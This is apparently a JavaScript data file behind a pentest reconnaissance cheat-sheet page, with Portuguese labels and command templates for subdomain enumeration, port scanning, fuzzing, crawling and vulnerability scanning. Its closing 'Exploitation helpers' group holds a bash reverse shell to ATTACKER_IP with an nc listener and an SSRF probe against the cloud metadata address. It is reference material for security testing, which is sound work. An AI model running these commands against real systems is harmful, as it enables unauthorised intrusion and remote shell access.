// Command templates with {{variable}} placeholders.
// Substituted at render-time. Variables shared across commands keep a single
// input field at the top of the page.

export const RECON_VARIABLES = [
  { id: 'domain', label: 'Domínio', placeholder: 'example.com', default: 'example.com' },
  { id: 'url',    label: 'URL completa', placeholder: 'https://example.com', default: 'https://example.com' },
  { id: 'host',   label: 'Host/IP', placeholder: '203.0.113.10', default: '203.0.113.10' },
  { id: 'port',   label: 'Porta', placeholder: '443', default: '443' },
  { id: 'wordlist', label: 'Wordlist', placeholder: '/usr/share/seclists/...', default: '/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt' },
  { id: 'output', label: 'Pasta de saída', placeholder: './recon', default: './recon' }
]

export const RECON_GROUPS = [
  {
    id: 'subdomain',
    title: 'Subdomain Enumeration',
    items: [
      { name: 'subfinder', desc: 'Discovery passivo rápido', cmd: 'subfinder -d {{domain}} -all -recursive -o {{output}}/subs.txt' },
      { name: 'amass passivo', desc: 'Amass apenas com fontes passivas', cmd: 'amass enum -passive -d {{domain}} -o {{output}}/amass-passive.txt' },
      { name: 'assetfinder', desc: 'Tool simples e rápida', cmd: 'assetfinder --subs-only {{domain}} | tee {{output}}/assetfinder.txt' },
      { name: 'crt.sh', desc: 'Certificate transparency', cmd: 'curl -s "https://crt.sh/?q=%25.{{domain}}&output=json" | jq -r ".[].name_value" | sed "s/\\*\\.//g" | sort -u' },
      { name: 'github-subdomains', desc: 'Subdomains via GitHub', cmd: 'github-subdomains -d {{domain}} -t $GITHUB_TOKEN -o {{output}}/gh-subs.txt' },
      { name: 'chaos (PD)', desc: 'API ProjectDiscovery Chaos', cmd: 'chaos -d {{domain}} -o {{output}}/chaos.txt' },
      { name: 'merge & dedup', desc: 'Combinar e remover duplicatas', cmd: 'cat {{output}}/*.txt | sort -u > {{output}}/all-subs.txt' }
    ]
  },
  {
    id: 'dns-prob',
    title: 'DNS & HTTP Probing',
    items: [
      { name: 'dnsx (resolve)', desc: 'Resolver subdomains', cmd: 'dnsx -l {{output}}/all-subs.txt -resp -a -aaaa -cname -o {{output}}/resolved.txt' },
      { name: 'massdns', desc: 'Resolução em massa com resolvers', cmd: 'massdns -r resolvers.txt -t A -o S -w {{output}}/massdns.txt {{output}}/all-subs.txt' },
      { name: 'httpx', desc: 'Probing HTTP', cmd: 'httpx -l {{output}}/all-subs.txt -title -tech-detect -status-code -ip -follow-redirects -o {{output}}/httpx.txt' },
      { name: 'httpx CDN-aware', desc: 'Incluir info de CDN', cmd: 'httpx -l {{output}}/all-subs.txt -cdn -threads 100 -o {{output}}/httpx-cdn.txt' },
      { name: 'aquatone screenshots', desc: 'Screenshots de todos hosts', cmd: 'cat {{output}}/httpx.txt | aquatone -out {{output}}/aquatone' },
      { name: 'gowitness', desc: 'Alternativa moderna ao aquatone', cmd: 'gowitness file -f {{output}}/httpx.txt --screenshot-path {{output}}/screenshots' }
    ]
  },
  {
    id: 'portscan',
    title: 'Port Scanning',
    items: [
      { name: 'nmap top1000', desc: 'Scan rápido top portas', cmd: 'nmap -sS -T4 --top-ports 1000 {{host}} -oA {{output}}/nmap-top' },
      { name: 'nmap all ports', desc: 'Full TCP scan', cmd: 'nmap -p- -sS --min-rate 5000 -T4 {{host}} -oA {{output}}/nmap-full' },
      { name: 'nmap service+scripts', desc: 'Detecção de versão + NSE', cmd: 'nmap -sV -sC -p 80,443,8080,8443 {{host}} -oA {{output}}/nmap-srv' },
      { name: 'nmap vuln scripts', desc: 'NSE vulnerability', cmd: 'nmap -sV --script="vuln" {{host}} -oA {{output}}/nmap-vuln' },
      { name: 'naabu', desc: 'Port scan moderno e rápido', cmd: 'naabu -host {{host}} -top-ports 1000 -nmap-cli "nmap -sV -sC" -o {{output}}/naabu.txt' },
      { name: 'masscan all', desc: 'Scan massivo', cmd: 'masscan {{host}}/24 -p1-65535 --rate=10000 -oG {{output}}/masscan.txt' }
    ]
  },
  {
    id: 'web-discovery',
    title: 'Web Content Discovery',
    items: [
      { name: 'ffuf directories', desc: 'Fuzzing de diretórios', cmd: 'ffuf -u {{url}}/FUZZ -w {{wordlist}} -mc 200,204,301,302,307,401,403 -fs 0 -o {{output}}/ffuf-dirs.json -of json' },
      { name: 'ffuf VHosts', desc: 'Virtual host discovery', cmd: 'ffuf -u {{url}}/ -H "Host: FUZZ.{{domain}}" -w {{wordlist}} -fs 4242' },
      { name: 'ffuf params', desc: 'Parameter fuzzing GET', cmd: 'ffuf -u "{{url}}/?FUZZ=test" -w params.txt -fs 4242' },
      { name: 'feroxbuster recursivo', desc: 'Brute force recursivo', cmd: 'feroxbuster -u {{url}} -w {{wordlist}} -d 3 -t 50 -o {{output}}/ferox.txt' },
      { name: 'gobuster dir', desc: 'Gobuster padrão', cmd: 'gobuster dir -u {{url}} -w {{wordlist}} -t 50 -o {{output}}/gobuster.txt' },
      { name: 'dirsearch', desc: 'Dirsearch com extensões', cmd: 'dirsearch -u {{url}} -e php,asp,aspx,jsp,html,js,json -o {{output}}/dirsearch.txt' }
    ]
  },
  {
    id: 'crawling',
    title: 'Crawling & URL Extraction',
    items: [
      { name: 'katana', desc: 'Crawler moderno (PD)', cmd: 'katana -u {{url}} -d 5 -jc -kf all -o {{output}}/katana.txt' },
      { name: 'gospider', desc: 'Crawler para JS/forms', cmd: 'gospider -s {{url}} -d 5 -c 10 -o {{output}}/gospider' },
      { name: 'gau', desc: 'URLs do Wayback/CommonCrawl/AlienVault', cmd: 'gau {{domain}} --o {{output}}/gau.txt' },
      { name: 'waymore', desc: 'Wayback + outras fontes', cmd: 'waymore -i {{domain}} -mode U -oU {{output}}/waymore.txt' },
      { name: 'paramspider', desc: 'Extrair parâmetros únicos', cmd: 'paramspider -d {{domain}} -o {{output}}/params.txt' },
      { name: 'subjs', desc: 'Extrair arquivos JS', cmd: 'cat {{output}}/httpx.txt | subjs | sort -u > {{output}}/js.txt' }
    ]
  },
  {
    id: 'vuln-scan',
    title: 'Vulnerability Scanning',
    items: [
      { name: 'nuclei completo', desc: 'Todos templates default', cmd: 'nuclei -l {{output}}/httpx.txt -o {{output}}/nuclei.txt' },
      { name: 'nuclei tagged', desc: 'Apenas tags específicas', cmd: 'nuclei -l {{output}}/httpx.txt -tags cve,exposure,misconfig -o {{output}}/nuclei-tagged.txt' },
      { name: 'nuclei severidade', desc: 'Critical/High apenas', cmd: 'nuclei -l {{output}}/httpx.txt -severity critical,high -o {{output}}/nuclei-high.txt' },
      { name: 'nikto', desc: 'Scanner clássico', cmd: 'nikto -h {{url}} -o {{output}}/nikto.txt' },
      { name: 'wpscan', desc: 'WordPress', cmd: 'wpscan --url {{url}} --enumerate vp,vt,u --api-token $WPSCAN_TOKEN' },
      { name: 'sqlmap', desc: 'SQL injection automático (cuidado)', cmd: 'sqlmap -u "{{url}}/?id=1" --batch --random-agent --level=3 --risk=2 --dbs' }
    ]
  },
  {
    id: 'specific',
    title: 'Targeted Tools',
    items: [
      { name: 'subjack (takeover)', desc: 'Detectar subdomain takeover', cmd: 'subjack -w {{output}}/all-subs.txt -t 100 -timeout 30 -ssl -c fingerprints.json -v' },
      { name: 'tlsx', desc: 'Inspeção TLS', cmd: 'tlsx -l {{output}}/all-subs.txt -san -cn -o {{output}}/tls.txt' },
      { name: 's3-buckets', desc: 'Hunting buckets S3', cmd: 's3scanner scan -f buckets.txt' },
      { name: 'trufflehog (Git)', desc: 'Secrets em repositório', cmd: 'trufflehog git https://github.com/org/repo --json' },
      { name: 'corsy', desc: 'CORS misconfig scanner', cmd: 'python3 corsy.py -i {{output}}/httpx.txt -t 40' },
      { name: 'kiterunner (API)', desc: 'API endpoint discovery', cmd: 'kr scan {{url}} -w routes-large.kite -j 100' },
      { name: 'jaeles', desc: 'Active vuln scanner', cmd: 'jaeles scan -s ~/.jaeles/community-signatures -u {{url}}' }
    ]
  },
  {
    id: 'exploitation',
    title: 'Exploitation helpers',
    items: [
      { name: 'curl verbose probe', desc: 'Inspecionar request/response', cmd: 'curl -sk -i -X GET "{{url}}" -H "User-Agent: Mozilla/5.0" -H "X-Forwarded-For: 127.0.0.1"' },
      { name: 'curl SSRF probe', desc: 'Header injection + Host bypass', cmd: 'curl -sk -i "{{url}}" -H "Host: 169.254.169.254" -H "X-Forwarded-Host: evil.com"' },
      { name: 'ssrf-king (interactsh)', desc: 'Iniciar collaborator', cmd: 'interactsh-client -v' },
      { name: 'reverse shell (bash)', desc: 'TCP reverse shell', cmd: "bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'" },
      { name: 'listener (nc)', desc: 'Catch reverse shell', cmd: 'nc -lvnp 4444' },
      { name: 'python http server', desc: 'Servir arquivos rapidamente', cmd: 'python3 -m http.server 8000' }
    ]
  }
]
